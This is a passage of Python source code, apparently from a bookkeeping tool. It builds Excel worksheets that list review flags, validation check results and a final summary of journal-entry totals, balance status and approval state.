        "Confidence", "State", "Resolved by", "Resolution",
    ]
    _write_headers(sheet, headers)

    row = 2
    for flag in run.flags:
        sheet.cell(row=row, column=1, value=flag.kind.value.replace("_", " "))
        blocking = sheet.cell(row=row, column=2, value="yes" if flag.is_blocking else "no")
        if flag.is_blocking and flag.status is FlagStatus.OPEN:
            blocking.font = _FAIL_FONT
            blocking.fill = _WARN_FILL
        sheet.cell(row=row, column=3, value=flag.title)
        sheet.cell(row=row, column=4, value=flag.detail)
        sheet.cell(row=row, column=5, value=flag.suggestion)
        sheet.cell(row=row, column=6, value=flag.source_document_name)
        if flag.confidence is not None:
            confidence = sheet.cell(row=row, column=7, value=_money(flag.confidence))
            confidence.number_format = PERCENT_FORMAT
        sheet.cell(row=row, column=8, value=flag.status.value)
        sheet.cell(row=row, column=9, value=flag.resolved_by.email if flag.resolved_by else "")
        sheet.cell(row=row, column=10, value=flag.resolution)
        for column in (4, 5, 10):
            sheet.cell(row=row, column=column).alignment = Alignment(wrap_text=True, vertical="top")
        row += 1

    for entry in run.journal_entries:
        if not entry.review_note and entry.review_status.value == "pending":
            continue
        sheet.cell(row=row, column=1, value="journal entry review")
        sheet.cell(row=row, column=2, value="no")
        sheet.cell(row=row, column=3, value=f"Entry {entry.id}: {entry.memo}"[:200])
        sheet.cell(row=row, column=4, value=entry.review_note)
        sheet.cell(row=row, column=8, value=entry.review_status.value)
        sheet.cell(
            row=row, column=9,
            value=entry.reviewed_at.isoformat(timespec="seconds") if entry.reviewed_at else "",
        )
        row += 1

    if row == 2:
        sheet.cell(row=2, column=1, value="Nothing was flagged and no reviewer notes were added.")

    _write_headers(sheet, headers)
    _autosize(sheet, maximum=70)


# --- 10. Validation checks ------------------------------------------------


def _validation_checks(workbook: Workbook, validation: dict) -> None:
    sheet = _sheet(workbook, "14. Validation checks")
    sheet.cell(row=1, column=1, value="Validation").font = _TITLE_FONT

    passed = bool(validation.get("passed"))
    verdict = sheet.cell(
        row=2, column=1,
        value="All checks passed." if passed else "One or more checks FAILED.",
    )
    verdict.font = _PASS_FONT if passed else _FAIL_FONT
    sheet.cell(row=3, column=1, value=f"Evaluated at {validation.get('evaluated_at', 'unknown')}")

    headers = ["Check", "Result", "Detail"]
    _write_headers(sheet, headers, row=5)

    for row, check in enumerate(validation.get("checks") or [], start=6):
        sheet.cell(row=row, column=1, value=check.get("check", ""))
        result = sheet.cell(row=row, column=2, value="pass" if check.get("passed") else "FAIL")
        result.font = _PASS_FONT if check.get("passed") else _FAIL_FONT
        if not check.get("passed"):
            result.fill = _WARN_FILL
        sheet.cell(row=row, column=3, value=check.get("detail", ""))

    _autosize(sheet)


# --- 11. Final output summary ---------------------------------------------


def _final_summary(workbook: Workbook, run: BookkeepingRun, validation: dict) -> None:
    sheet = _sheet(workbook, "15. Final summary")
    sheet.cell(row=1, column=1, value="Final summary").font = _TITLE_FONT

    row = 3
    if run.summary:
        sheet.cell(row=row, column=1, value="What was done").font = Font(bold=True)
        note = sheet.cell(row=row + 1, column=1, value=run.summary)
        note.alignment = Alignment(wrap_text=True, vertical="top")
        sheet.column_dimensions["A"].width = 110
        row += 3

    total_debit = sum((entry.total_debit for entry in run.journal_entries), Decimal("0"))
    total_credit = sum((entry.total_credit for entry in run.journal_entries), Decimal("0"))

    row = _kv(sheet, row, "Journal entries", len(run.journal_entries))
    row = _kv(sheet, row, "Entries that balance",
              sum(1 for entry in run.journal_entries if entry.balances))
    debit_cell = sheet.cell(row=row, column=2)
    row = _kv(sheet, row, "Total debits", _money(total_debit))
    debit_cell.number_format = MONEY_FORMAT
    credit_cell = sheet.cell(row=row, column=2)
    row = _kv(sheet, row, "Total credits", _money(total_credit))
    credit_cell.number_format = MONEY_FORMAT
    balanced = sheet.cell(row=row, column=2)
    row = _kv(sheet, row, "In balance", "yes" if total_debit == total_credit else "NO")
    balanced.font = _PASS_FONT if total_debit == total_credit else _FAIL_FONT
    row += 1

    open_flags = [flag for flag in run.flags if flag.status is FlagStatus.OPEN]
    row = _kv(sheet, row, "Flags raised", len(run.flags))
    row = _kv(sheet, row, "Flags still open", len(open_flags))
    row = _kv(sheet, row, "Blocking flags still open",
              len([flag for flag in open_flags if flag.is_blocking]))
    row += 1

    row = _kv(sheet, row, "Validation", "passed" if validation.get("passed") else "FAILED")
    # Not "cleared for upload": a workbook is generated *before* anyone can approve the
    # package it belongs to, so that field could only ever say "no" and would read as a
    # verdict rather than a timing artefact. What the workbook can honestly report is
    # whether it satisfied the gate at the moment it was written.
    row = _kv(
        sheet, row, "Outstanding at generation",
        "nothing — the gate passed"
        if validation.get("passed")
        else "; ".join(
            check["check"]
            for check in validation.get("checks", [])
            if not check.get("passed")
        ),
    )
    row = _kv(
        sheet, row, "Approval still required",
        "no — this run was already approved" if run.approved_at else "yes, before upload",
    )
    row = _kv(sheet, row, "Workbook generated", datetime.now(UTC).isoformat(timespec="seconds"))

    _autosize(sheet)
